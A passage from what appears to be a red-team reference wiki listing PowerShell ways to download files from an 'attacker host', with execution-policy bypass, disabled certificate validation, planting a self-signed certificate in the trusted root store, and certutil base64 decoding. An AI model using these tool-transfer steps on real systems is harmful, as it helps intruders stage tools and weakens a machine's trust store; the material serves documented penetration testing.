Start-BitsTransfer -Source "https://${ATT_HOST}:$ATT_PORT$ATT_PATH$RFILE" -Destination $pwd\$RFILE; (Get-FileHash $RFILE -Algorithm MD5).Hash;
```

**NOTE**: the X.509 certificate's `Common Name` field must contain, either:
  * DNS resolvable hostname
  * IP address of web server

**6. [CLIENT] remove self-signed X.509 certificate from local certificate store**

```
Get-ChildItem -Path "Cert:\LocalMachine\Root" | Where-Object {$_.Subject -match $ATT_HOSTNAME} | Remove-Item -Force;
```

## `System.Net.WebClient.DownloadFile` (HTTP; HTTPS)

[https://learn.microsoft.com/en-us/dotnet/api/system.net.webclient.downloadfile](https://learn.microsoft.com/en-us/dotnet/api/system.net.webclient.downloadfile)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * .NET class method
  * HTTPS working with self-signed X.509 certificate
    * install certificate in certificate store, under *Current User ➔ Trusted Root Certification Authorities*
    * its `Common Name` field must contain, either:
      * DNS resolvable hostname
      * IP address of web server

### (HTTP/HTTPS)

**1. [CLIENT] open PowerShell session**

*(open command prompt)*

```
powershell.exe -ep bypass -nop
```

**2. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="80";
$ATT_PATH="/";
$RFILE="testfile_200MB";
```

**3. [CLIENT] download file**

```
(New-Object -TypeName System.Net.WebClient).DownloadFile("http://${ATT_HOST}:$ATT_PORT$ATT_PATH$RFILE","$pwd\$RFILE"); (Get-FileHash $RFILE -Algorithm MD5).Hash;
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/PS/barabbas_-_client_-_win_-_dl_-_PS_-_System_Net_WebClient_DownloadFile_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/PS/barabbas_-_client_-_win_-_dl_-_PS_-_System_Net_WebClient_DownloadFile_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS with self-signed X.509 certificate) - no check certificate

**1. [CLIENT] open PowerShell session**

*(open command prompt)*

```
powershell.exe -ep bypass -nop
```

**2. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="443";
$ATT_PATH="/";
$RFILE="testfile_200MB";
```

**3. [CLIENT] disable X.509 certificate validation**

```
[System.Net.ServicePointManager]::ServerCertificateValidationCallback={$true};[System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;
```

**4. [CLIENT] download file**

```
(New-Object -TypeName System.Net.WebClient).DownloadFile("https://${ATT_HOST}:$ATT_PORT$ATT_PATH$RFILE","$pwd\$RFILE"); (Get-FileHash $RFILE -Algorithm MD5).Hash;
```

### (HTTPS with self-signed X.509 certificate) - check certificate

**1. [CLIENT] open PowerShell session**

*(open command prompt with **local administrative privileges**)*

```
powershell.exe -ep bypass -nop
```

**2. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="443";
$ATT_PATH="/";
$RFILE="testfile_200MB";
```

**3. [CLIENT] download self-signed X.509 certificate and add it to local certificate store**

```
[System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $webRequest=[Net.WebRequest]::Create("https://$ATT_HOST`:$ATT_PORT/"); try {$webRequest.GetResponse()} catch {}; $cert=$webRequest.ServicePoint.Certificate; $ATT_HOSTNAME=($cert.Issuer.Split(',')[0]).Substring(3); $certBytes=$cert.Export([Security.Cryptography.X509Certificates.X509ContentType]::Cert); $oPem=(New-Object System.Text.StringBuilder); $oPem.AppendLine("-----BEGIN CERTIFICATE-----") > $null; $oPem.AppendLine([System.Convert]::ToBase64String($certBytes,1)) > $null; $oPem.AppendLine("-----END CERTIFICATE-----") > $null; $oPem.ToString() | Out-File $pwd\cert.pem; Import-Certificate -FilePath "$pwd\cert.pem" -CertStoreLocation "Cert:\LocalMachine\Root" > $null; Remove-Item -Force $pwd\cert.pem;
```

**4. [CLIENT] download file**

```
(New-Object -TypeName System.Net.WebClient).DownloadFile("https://${ATT_HOST}:$ATT_PORT$ATT_PATH$RFILE","$pwd\$RFILE"); (Get-FileHash $RFILE -Algorithm MD5).Hash;
```

**NOTE**: the X.509 certificate's `Common Name` field must contain, either:
  * DNS resolvable hostname
  * IP address of web server

**5. [CLIENT] remove self-signed X.509 certificate from local certificate store**

```
Get-ChildItem -Path "Cert:\LocalMachine\Root" | Where-Object {$_.Subject -match $ATT_HOSTNAME} | Remove-Item -Force;
```

## `System.Net.WebClient.DownloadString` (HTTP; HTTPS)

[https://learn.microsoft.com/en-us/dotnet/api/system.net.webclient.downloadstring](https://learn.microsoft.com/en-us/dotnet/api/system.net.webclient.downloadstring)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * .NET class method
  * using base64 encoding to avoid various complications with file transfer (not further analyzed)
    * target web server must host base64-encoded version of target file (with `.b64` appended to filename)
  * using `certutil.exe` over PowerShell for base64 decoding to avoid performance issues with decoding (larger files)
    * for a pure PowerShell solution replace the `certutil.exe` command with `[System.Convert]::FromBase64String((Get-Content $tmp)) | Set-Content -Encoding Byte $RFILE;`
  * HTTPS working with self-signed X.509 certificate
    * install certificate in certificate store, under *Current User ➔ Trusted Root Certification Authorities*
    * its `Common Name` field must contain, either:
      * DNS resolvable hostname
      * IP address of web server

### (HTTP/HTTPS)

**1. [SERVER] base64-encode target file**

```
export LFILE="testfile_200MB";
cat $LFILE | base64 -w0 > ${LFILE}.b64;
```

**2. [CLIENT] open PowerShell session**

*(open command prompt)*

```
powershell.exe -ep bypass -nop
```

**3. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="80";
$ATT_PATH="/";
$RFILE="testfile_200MB";
```

**NOTE**: specify target file (i.e. not base64-encoded target file)

**4. [CLIENT] download file**

```
$tmp="${RFILE}.b64"; $res=(New-Object -TypeName System.Net.WebClient).DownloadString("http://${ATT_HOST}:$ATT_PORT$ATT_PATH$tmp");
```

**NOTE**: if using HTTPS, replace `http` with `https`

**5. [CLIENT] wait for file to finish downloading**

**6. [CLIENT] base64-decode file**

```
$noBOM=(New-Object -TypeName System.Text.UTF8Encoding $False); [System.IO.File]::WriteAllLines($tmp,$res,$noBOM); certutil.exe -decode $tmp $RFILE > $nul; Remove-Item -Force $pwd\$tmp; (Get-FileHash $RFILE -Algorithm MD5).Hash;
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/PS/barabbas_-_client_-_win_-_dl_-_PS_-_System_Net_WebClient_DownloadString_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/PS/barabbas_-_client_-_win_-_dl_-_PS_-_System_Net_WebClient_DownloadString_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS with self-signed X.509 certificate) - no check certificate

**1. [CLIENT] open PowerShell session**

*(open command prompt)*

```
powershell.exe -ep bypass -nop
```

**2. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="443";
$ATT_PATH="/";
$RFILE="testfile_200MB";
```

**3. [CLIENT] disable X.509 certificate validation**

```
[System.Net.ServicePointManager]::ServerCertificateValidationCallback={$true}; [System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;
```

**4. [CLIENT] download file**

```
$tmp="${RFILE}.b64"; $res=(New-Object -TypeName System.Net.WebClient).DownloadString("https://${ATT_HOST}:$ATT_PORT$ATT_PATH$tmp");
```

**5. [CLIENT] wait for file to finish downloading**

**6. [CLIENT] base64-decode file**

```
$noBOM=(New-Object -TypeName System.Text.UTF8Encoding $False); [System.IO.File]::WriteAllLines($tmp,$res,$noBOM); certutil.exe -decode $tmp $RFILE > $nul; Remove-Item -Force $pwd\$tmp; (Get-FileHash $RFILE -Algorithm MD5).Hash;
```

### (HTTPS with self-signed X.509 certificate) - check certificate

**1. [SERVER] base64-encode target file**

```
export LFILE="testfile_200MB";
cat $LFILE | base64 -w0 > ${LFILE}.b64;
```

**2. [CLIENT] open PowerShell session**

*(open command prompt with **local administrative privileges**)*

```
powershell.exe -ep bypass -nop
```

**3. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="443";
$ATT_PATH="/";
$RFILE="testfile_200MB";
```

**NOTE**: specify target file (i.e. not base64-encoded target file)

**4. [CLIENT] download self-signed X.509 certificate and add it to local certificate store**

```
[System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $webRequest=[Net.WebRequest]::Create("https://$ATT_HOST`:$ATT_PORT/"); try {$webRequest.GetResponse()} catch {}; $cert=$webRequest.ServicePoint.Certificate; $ATT_HOSTNAME=($cert.Issuer.Split(',')[0]).Substring(3); $certBytes=$cert.Export([Security.Cryptography.X509Certificates.X509ContentType]::Cert); $oPem=(New-Object System.Text.StringBuilder); $oPem.AppendLine("-----BEGIN CERTIFICATE-----") > $null; $oPem.AppendLine([System.Convert]::ToBase64String($certBytes,1)) > $null; $oPem.AppendLine("-----END CERTIFICATE-----") > $null; $oPem.ToString() | Out-File $pwd\cert.pem; Import-Certificate -FilePath "$pwd\cert.pem" -CertStoreLocation "Cert:\LocalMachine\Root" > $null; Remove-Item -Force $pwd\cert.pem;
```

**5. [CLIENT] download file**

```
$tmp="${RFILE}.b64"; $res=(New-Object -TypeName System.Net.WebClient).DownloadString("https://${ATT_HOST}:$ATT_PORT$ATT_PATH$tmp");
```

**NOTE**: the X.509 certificate's `Common Name` field must contain, either:
  * DNS resolvable hostname
  * IP address of web server

**6. [CLIENT] wait for file to finish downloading**

**7. [CLIENT] base64-decode file**

```
$noBOM=(New-Object -TypeName System.Text.UTF8Encoding $False); [System.IO.File]::WriteAllLines($tmp,$res,$noBOM); certutil.exe -decode $tmp $RFILE > $nul; Remove-Item -Force $pwd\$tmp; (Get-FileHash $RFILE -Algorithm MD5).Hash;
```

**8. [CLIENT] remove self-signed X.509 certificate from local certificate store**

```
Get-ChildItem -Path "Cert:\LocalMachine\Root" | Where-Object {$_.Subject -match $ATT_HOSTNAME} | Remove-Item -Force;
```

## `System.Net.WebRequest` (HTTP; HTTPS)

[https://learn.microsoft.com/en-us/dotnet/api/system.net.webrequest](https://learn.microsoft.com/en-us/dotnet/api/system.net.webrequest)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * .NET class
  * using base64 encoding to avoid various complications with file transfer (not further analyzed)
    * target web server must host base64-encoded version of target file (with `.b64` appended to filename)
  * using `certutil.exe` over PowerShell for base64 decoding to avoid performance issues with decoding (larger files)
    * for a pure PowerShell solution replace the `certutil.exe` command with `[System.Convert]::FromBase64String((Get-Content $tmp)) | Set-Content -Encoding Byte $RFILE;`
  * HTTPS working with self-signed X.509 certificate
    * install certificate in certificate store, under *Current User ➔ Trusted Root Certification Authorities*
    * its `Common Name` field must contain, either:
      * DNS resolvable hostname
      * IP address of web server

### (HTTP/HTTPS)

**1. [SERVER] base64-encode target file**

```
export LFILE="testfile_200MB";
cat $LFILE | base64 -w0 > ${LFILE}.b64;
```

**2. [CLIENT] open PowerShell session**

*(open command prompt)*

```
powershell.exe -ep bypass -nop
```

**3. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="80";
$ATT_PATH="/";
$RFILE="testfile_200MB";
```

**NOTE**: specify target file (i.e. not base64-encoded target file)

**4. [CLIENT] download file**

```
$tmp="${RFILE}.b64"; $res=([System.IO.StreamReader]::new([System.Net.WebRequest]::Create("http://${ATT_HOST}:$ATT_PORT$ATT_PATH$tmp").GetResponse().GetResponseStream()).ReadToEnd());

```

**NOTE**: if using HTTPS, replace `http` with `https`

**5. [CLIENT] wait for file to finish downloading**

**6. [CLIENT] base64-decode file**

```
$noBOM=(New-Object -TypeName System.Text.UTF8Encoding $False); [System.IO.File]::WriteAllLines($tmp,$res,$noBOM); certutil.exe -decode $tmp $RFILE > $nul; Remove-Item -Force $pwd\$tmp; (Get-FileHash $RFILE -Algorithm MD5).Hash;
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/PS/barabbas_-_client_-_win_-_dl_-_PS_-_System_Net_WebRequest_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/PS/barabbas_-_client_-_win_-_dl_-_PS_-_System_Net_WebRequest_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS with self-signed X.509 certificate) - no check certificate

**1. [CLIENT] open PowerShell session**

*(open command prompt)*

```
powershell.exe -ep bypass -nop
```

**2. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="443";
$ATT_PATH="/";
$RFILE="testfile_200MB";
```

**3. [CLIENT] disable X.509 certificate validation**

```
[System.Net.ServicePointManager]::ServerCertificateValidationCallback={$true}; [System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;
```

**4. [CLIENT] download file**

```
$tmp="${RFILE}.b64"; $res=([System.IO.StreamReader]::new([System.Net.WebRequest]::Create("https://${ATT_HOST}:$ATT_PORT$ATT_PATH$tmp").GetResponse().GetResponseStream()).ReadToEnd());
```

**5. [CLIENT] wait for file to finish downloading**

**6. [CLIENT] base64-decode file**

```
$noBOM=(New-Object -TypeName System.Text.UTF8Encoding $False); [System.IO.File]::WriteAllLines($tmp,$res,$noBOM); certutil.exe -decode $tmp $RFILE > $nul; Remove-Item -Force $pwd\$tmp; (Get-FileHash $RFILE -Algorithm MD5).Hash;
```

### (HTTPS with self-signed X.509 certificate) - check certificate

**1. [SERVER] base64-encode target file**

```
export LFILE="testfile_200MB";
cat $LFILE | base64 -w0 > ${LFILE}.b64;
```

**2. [CLIENT] open PowerShell session**

*(open command prompt with **local administrative privileges**)*

```
powershell.exe -ep bypass -nop
```

**3. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="443";
$ATT_PATH="/";
$RFILE="testfile_200MB";
```

**NOTE**: specify target file (i.e. not base64-encoded target file)

**4. [CLIENT] download self-signed X.509 certificate and add it to local certificate store**

```
[System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $webRequest=[Net.WebRequest]::Create("https://$ATT_HOST`:$ATT_PORT/"); try {$webRequest.GetResponse()} catch {}; $cert=$webRequest.ServicePoint.Certificate; $ATT_HOSTNAME=($cert.Issuer.Split(',')[0]).Substring(3); $certBytes=$cert.Export([Security.Cryptography.X509Certificates.X509ContentType]::Cert); $oPem=(New-Object System.Text.StringBuilder); $oPem.AppendLine("-----BEGIN CERTIFICATE-----") > $null; $oPem.AppendLine([System.Convert]::ToBase64String($certBytes,1)) > $null; $oPem.AppendLine("-----END CERTIFICATE-----") > $null; $oPem.ToString() | Out-File $pwd\cert.pem; Import-Certificate -FilePath "$pwd\cert.pem" -CertStoreLocation "Cert:\LocalMachine\Root" > $null; Remove-Item -Force $pwd\cert.pem;
```

**5. [CLIENT] download file**

```
$tmp="${RFILE}.b64"; $res=([System.IO.StreamReader]::new([System.Net.WebRequest]::Create("https://${ATT_HOST}:$ATT_PORT$ATT_PATH$tmp").GetResponse().GetResponseStream()).ReadToEnd());

```

**NOTE**: the X.509 certificate's `Common Name` field must contain, either:
  * DNS resolvable hostname
  * IP address of web server

**6. [CLIENT] wait for file to finish downloading**

**7. [CLIENT] base64-decode file**

```
$noBOM=(New-Object -TypeName System.Text.UTF8Encoding $False); [System.IO.File]::WriteAllLines($tmp,$res,$noBOM); certutil.exe -decode $tmp $RFILE > $nul;Remove-Item -Force $pwd\$tmp; (Get-FileHash $RFILE -Algorithm MD5).Hash;
```

**8. [CLIENT] remove self-signed X.509 certificate from local certificate store**

```
Get-ChildItem -Path "Cert:\LocalMachine\Root" | Where-Object {$_.Subject -match $ATT_HOSTNAME} | Remove-Item -Force;
```

## `System.Xml.XmlDocument` (HTTP; HTTPS)

[https://learn.microsoft.com/en-us/dotnet/api/system.xml.xmldocument](https://learn.microsoft.com/en-us/dotnet/api/system.xml.xmldocument)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * .NET class
  * using base64 encoding to avoid various complications with file transfer (not further analyzed)
    * target web server must host base64-encoded version of target file (with `.b64` appended to filename)
  * using `certutil.exe` over PowerShell for base64 decoding to avoid performance issues with decoding (larger files)
    * for a pure PowerShell solution replace the `certutil.exe` command with `[System.Convert]::FromBase64String((Get-Content $tmp)) | Set-Content -Encoding Byte $RFILE;`
  * HTTPS working with self-signed X.509 certificate
    * install certificate in certificate store, under *Current User ➔ Trusted Root Certification Authorities*
    * its `Common Name` field must contain, either:
      * DNS resolvable hostname
      * IP address of web server

### (HTTP/HTTPS)

**1. [SERVER] base64-encode target file and save to XML file**

```
export LFILE="testfile_200MB";
echo -e "<?xml version=\"1.0\"?>\n<b64>$(cat $LFILE | base64 -w0)</b64>" > dl.xml;
```

**2. [CLIENT] open PowerShell session**

*(open command prompt)*

```
powershell.exe -ep bypass -nop
```

**3. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="80";
$ATT_PATH="/";
$RFILE="testfile_200MB";
```

**4. [CLIENT] download file**

```
$tmp="${RFILE}.b64"; $res=(New-Object -TypeName System.Xml.XmlDocument); $res.Load("http://${ATT_HOST}:$ATT_PORT${ATT_PATH}dl.xml");
```

**NOTE**: if using HTTPS, replace `http` with `https`

**5. [CLIENT] wait for file to finish downloading**

**6. [CLIENT] base64-decode file**

```
$noBOM=(New-Object -TypeName System.Text.UTF8Encoding $False); [System.IO.File]::WriteAllLines($tmp,$res.b64,$noBOM); certutil.exe -decode $tmp $RFILE > $nul; Remove-Item -Force $pwd\$tmp; (Get-FileHash $RFILE -Algorithm MD5).Hash;
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/PS/barabbas_-_client_-_win_-_dl_-_PS_-_System_Xml_XmlDocument_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/PS/barabbas_-_client_-_win_-_dl_-_PS_-_System_Xml_XmlDocument_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS with self-signed X.509 certificate) - no check certificate

**1. [SERVER] base64-encode target file and save to XML file**

```
export LFILE="testfile_200MB";
echo -e "<?xml version=\"1.0\"?>\n<b64>$(cat $LFILE | base64 -w0)</b64>" > dl.xml;
```

**2. [CLIENT] open PowerShell session**

*(open command prompt)*

```
powershell.exe -ep bypass -nop
```

**3. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="443";
$ATT_PATH="/";
$RFILE="testfile_200MB";
```

**4. [CLIENT] disable X.509 certificate validation**

```
[System.Net.ServicePointManager]::ServerCertificateValidationCallback={$true}; [System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12;
```

**5. [CLIENT] download file**

```
$tmp="${RFILE}.b64"; $res=(New-Object -TypeName System.Xml.XmlDocument); $res.Load("https://${ATT_HOST}:$ATT_PORT${ATT_PATH}dl.xml");
```

**6. [CLIENT] wait for file to finish downloading**

**7. [CLIENT] base64-decode file**

```
$noBOM=(New-Object -TypeName System.Text.UTF8Encoding $False); [System.IO.File]::WriteAllLines($tmp,$res.b64,$noBOM); certutil.exe -decode $tmp $RFILE > $nul; Remove-Item -Force $pwd\$tmp; (Get-FileHash $RFILE -Algorithm MD5).Hash;
```

### (HTTPS with self-signed X.509 certificate) - check certificate

**1. [SERVER] base64-encode target file and save to XML file**

```
export LFILE="testfile_200MB";
echo -e "<?xml version=\"1.0\"?>\n<b64>$(cat $LFILE | base64 -w0)</b64>" > dl.xml;
```

**2. [CLIENT] open PowerShell session**

*(open command prompt with **local administrative privileges**)*

```
powershell.exe -ep bypass -nop
```

**3. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="443";
$ATT_PATH="/";
$RFILE="testfile_200MB";
```

**4. [CLIENT] download self-signed X.509 certificate and add it to local certificate store**

```
[System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $webRequest=[Net.WebRequest]::Create("https://$ATT_HOST`:$ATT_PORT/"); try {$webRequest.GetResponse()} catch {}; $cert=$webRequest.ServicePoint.Certificate; $ATT_HOSTNAME=($cert.Issuer.Split(',')[0]).Substring(3); $certBytes=$cert.Export([Security.Cryptography.X509Certificates.X509ContentType]::Cert); $oPem=(New-Object System.Text.StringBuilder); $oPem.AppendLine("-----BEGIN CERTIFICATE-----") > $null; $oPem.AppendLine([System.Convert]::ToBase64String($certBytes,1)) > $null; $oPem.AppendLine("-----END CERTIFICATE-----") > $null; $oPem.ToString() | Out-File $pwd\cert.pem; Import-Certificate -FilePath "$pwd\cert.pem" -CertStoreLocation "Cert:\LocalMachine\Root" > $null; Remove-Item -Force $pwd\cert.pem;
```

**5. [CLIENT] download file**

```
$tmp="${RFILE}.b64"; $res=(New-Object -TypeName System.Xml.XmlDocument); $res.Load("https://${ATT_HOST}:$ATT_PORT${ATT_PATH}dl.xml");
```

**NOTE**: the X.509 certificate's `Common Name` field must contain, either:
  * DNS resolvable hostname
  * IP address of web server

**6. [CLIENT] wait for file to finish downloading**

**7. [CLIENT] base64-decode file**

```
$noBOM=(New-Object -TypeName System.Text.UTF8Encoding $False); [System.IO.File]::WriteAllLines($tmp,$res.b64,$noBOM); certutil.exe -decode $tmp $RFILE > $nul; Remove-Item -Force $pwd\$tmp; (Get-FileHash $RFILE -Algorithm MD5).Hash;
```

**8. [CLIENT] remove self-signed X.509 certificate from local certificate store**

```
Get-ChildItem -Path "Cert:\LocalMachine\Root" | Where-Object {$_.Subject -match $ATT_HOSTNAME} | Remove-Item -Force;
```

## `WinHttp.WinHttpRequest.5.1` (HTTP; HTTPS)

[https://learn.microsoft.com/en-us/windows/win32/winhttp/winhttprequest](https://learn.microsoft.com/en-us/windows/win32/winhttp/winhttprequest)

[https://learn.microsoft.com/en-us/windows/win32/winhttp/about-winhttp](https://learn.microsoft.com/en-us/windows/win32/winhttp/about-winhttp)

TESTED ON: Windows 10 (22H2); Windows Server 2022 (21H2)

**NOTES**:
  * COM object
    * utilises WinHTTP
  * using base64 encoding to avoid various complications with file transfer (not further analyzed)
    * target web server must host base64-encoded version of target file (with `.b64` appended to filename)
  * using `certutil.exe` over PowerShell for base64 decoding to avoid performance issues with decoding (larger files)
    * for a pure PowerShell solution replace the `certutil.exe` command with `[System.Convert]::FromBase64String((Get-Content $tmp)) | Set-Content -Encoding Byte $RFILE;`
  * HTTPS working with self-signed X.509 certificate
    * install certificate in certificate store, under *Current User ➔ Trusted Root Certification Authorities*
    * its `Common Name` field must contain, either:
      * DNS resolvable hostname
      * IP address of web server

### (HTTP/HTTPS)

**1. [SERVER] base64-encode target file**

```
export LFILE="testfile_200MB";
cat $LFILE | base64 -w0 > ${LFILE}.b64;
```

**2. [CLIENT] open PowerShell session**

*(open command prompt)*

```
powershell.exe -ep bypass -nop
```

**3. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="80";
$ATT_PATH="/";
$RFILE="testfile_200MB";
```

**NOTE**: specify target file (i.e. not base64-encoded target file)

**4. [CLIENT] download file**

```
$tmp="${RFILE}.b64"; $dl=(New-Object -ComObject WinHttp.WinHttpRequest.5.1); $dl.open("GET","http://${ATT_HOST}:$ATT_PORT$ATT_PATH$tmp",$false); $dl.send();
```

**NOTE**: if using HTTPS, replace `http` with `https`

**5. [CLIENT] wait for file to finish downloading**

**6. [CLIENT] base64-decode file**

```
$noBOM=(New-Object -TypeName System.Text.UTF8Encoding $False); [System.IO.File]::WriteAllLines($tmp,$dl.responseText,$noBOM); certutil.exe -decode $tmp $RFILE > $nul; Remove-Item -Force $pwd\$tmp; (Get-FileHash $RFILE -Algorithm MD5).Hash;
```

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/PS/barabbas_-_client_-_win_-_dl_-_PS_-_WinHttp_WinHttpRequest_5_1_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/win/dl/PS/barabbas_-_client_-_win_-_dl_-_PS_-_WinHttp_WinHttpRequest_5_1_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS with self-signed X.509 certificate) - check certificate

**1. [SERVER] base64-encode target file**

```
export LFILE="testfile_200MB";
cat $LFILE | base64 -w0 > ${LFILE}.b64;
```

**2. [CLIENT] open PowerShell session**

*(open command prompt with **local administrative privileges**)*

```
powershell.exe -ep bypass -nop
```

**3. [CLIENT] specify file transfer parameters**

```
$ATT_HOST="192.168.5.11";
$ATT_PORT="443";
$ATT_PATH="/";
$RFILE="testfile_200MB";
```

**NOTE**: specify target file (i.e. not base64-encoded target file)

**4. [CLIENT] download self-signed X.509 certificate and add it to local certificate store**

```
[System.Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; $webRequest=[Net.WebRequest]::Create("https://$ATT_HOST`:$ATT_PORT/"); try {$webRequest.GetResponse()} catch {}; $cert=$webRequest.ServicePoint.Certificate; $ATT_HOSTNAME=($cert.Issuer.Split(',')[0]).Substring(3); $certBytes=$cert.Export([Security.Cryptography.X509Certificates.X509ContentType]::Cert); $oPem=(New-Object System.Text.StringBuilder); $oPem.AppendLine("-----BEGIN CERTIFICATE-----") > $null; $oPem.AppendLine([System.Convert]::ToBase64String($certBytes,1)) > $null; $oPem.AppendLine("-----END CERTIFICATE-----") > $null; $oPem.ToString() | Out-File $pwd\cert.pem; Import-Certificate -FilePath "$pwd\cert.pem" -CertStoreLocation "Cert:\LocalMachine\Root" > $null; Remove-Item -Force $pwd\cert.pem;
```

**5. [CLIENT] download file**

```
$tmp="${RFILE}.b64"; $dl=(New-Object -ComObject WinHttp.WinHttpRequest.5.1); $dl.open("GET","https://${ATT_HOST}:$ATT_PORT$ATT_PATH$tmp",$false); $dl.send();
```

**NOTE**: the X.509 certificate's `Common Name` field must contain, either:
  * DNS resolvable hostname
  * IP address of web server

**6. [CLIENT] wait for file to finish downloading**

**7. [CLIENT] base64-decode file**

```
$noBOM=(New-Object -TypeName System.Text.UTF8Encoding $False); [System.IO.File]::WriteAllLines($tmp,$dl.responseText,$noBOM); certutil.exe -decode $tmp $RFILE > $nul; Remove-Item -Force $pwd\$tmp; (Get-FileHash $RFILE -Algorithm MD5).Hash;
```

**8. [CLIENT] remove self-signed X.509 certificate from local certificate store**

```
Get-ChildItem -Path "Cert:\LocalMachine\Root" | Where-Object {$_.Subject -match $ATT_HOSTNAME} | Remove-Item -Force
```